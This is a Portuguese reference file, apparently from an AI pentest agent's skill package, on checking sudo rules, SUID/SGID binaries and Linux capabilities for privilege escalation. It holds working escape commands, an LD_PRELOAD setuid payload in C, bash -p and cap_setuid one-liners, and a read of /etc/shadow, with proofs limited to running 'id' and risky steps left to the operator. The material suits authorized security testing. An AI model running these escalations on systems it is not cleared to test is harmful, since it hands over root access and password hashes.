# sudo, SUID e capabilities: conferência e prova

Serve ao passo 7 do `SKILL.md`. Para o método exato de um binário, consulte a entrada dele no GTFOBins na seção correspondente (Sudo, SUID, Capabilities); os exemplos abaixo mostram a forma da prova.

## sudo

Leitura de `sudo -n -l`:

- `(root) NOPASSWD: /usr/bin/<bin>`: roda `<bin>` como root sem senha.
- `(ALL : ALL) ALL`: root com a senha do usuário atual. Sem a senha, não é vetor; testar senha candidata conta no saldo.
- `env_keep+=LD_PRELOAD` ou `LD_LIBRARY_PATH`, `!env_reset`, ausência de `secure_path`: o ambiente do usuário chega ao comando.
- `(ALL, !root)`: ver CVE-2019-14287 em [exploits-cve.md](exploits-cve.md).

Prova por escape do binário permitido, executando só `id`:

```bash
sudo -n find /etc/hostname -exec id \; -quit
sudo -n vim -c ':!id' -c ':q!'
sudo -n env id
sudo -n awk 'BEGIN {system("id")}'
```

Script permitido por sudo: confira se o script, o diretório dele ou algo que ele chama é gravável por você (`ls -la`, `namei -l <caminho>`). Se for, a prova altera arquivo e segue a regra de cópia.

`LD_PRELOAD` preservado:

```c
/* pt-preload.c — gcc -fPIC -shared -nostartfiles -o /dev/shm/pt-<id>-preload.so pt-preload.c */
#include <stdlib.h>
#include <unistd.h>
void _init(void) { unsetenv("LD_PRELOAD"); setuid(0); system("id"); }
```

```bash
sudo -n LD_PRELOAD=/dev/shm/pt-<id>-preload.so <binario_permitido>
rm /dev/shm/pt-<id>-preload.so pt-preload.c
```

Sem compilador no alvo, compile numa máquina com a mesma arquitetura e libc compatível e transfira.

## SUID e SGID

Só interessa binário cujo dono é root (ou outro usuário alvo) e que não faz parte do padrão da distribuição, ou que faz mas tem método no GTFOBins.

```bash
ls -la <binario>; file <binario>
strings -n 6 <binario> | head -100                  # binário próprio: que comandos e caminhos ele chama?
ltrace <binario> 2>&1 | head; strace -f -e trace=execve <binario> 2>&1 | head
```

Prova por tipo:

```bash
# interpretador SUID
<binario_python> -c 'import os; os.setuid(0); os.system("id")'
# leitura arbitrária: basta ler um arquivo só de root
<binario> /etc/shadow | head -1
# shell SUID: precisa de -p para manter o euid
<binario_bash> -p -c id
```

Leitura arbitrária prova acesso ao que root lê (hash, chave) sem virar root; registre assim. Escrita arbitrária é pré-condição para os vetores de [vetores-arquivos-grupos-nfs.md](vetores-arquivos-grupos-nfs.md) e só se dispara com o gate de alteração.

Binário próprio que chama comando por nome relativo: PATH, em [vetores-cron-path-servicos.md](vetores-cron-path-servicos.md).

## Capabilities

```bash
getcap -r / 2>/dev/null
```

| Capability | O que dá | Prova |
|---|---|---|
| `cap_setuid` | Trocar para uid 0 | `<bin_python> -c 'import os; os.setuid(0); os.system("id")'` ou `<bin_perl> -e 'use POSIX qw(setuid); setuid(0); exec "id";'` |
| `cap_dac_read_search` | Ler qualquer arquivo | Ler um arquivo só de root |
| `cap_dac_override` | Ler e escrever qualquer arquivo | Leitura prova; escrita segue o gate de alteração |
| `cap_sys_admin`, `cap_sys_ptrace`, `cap_sys_module` | Montagem, injeção em processo, módulo de kernel | Caminho indireto e arriscado: registre como presente e discuta com o operador antes de disparar |

Só conta a capability com `+ep` (efetiva e permitida) num binário que você pode executar. `+i` isolado não eleva.
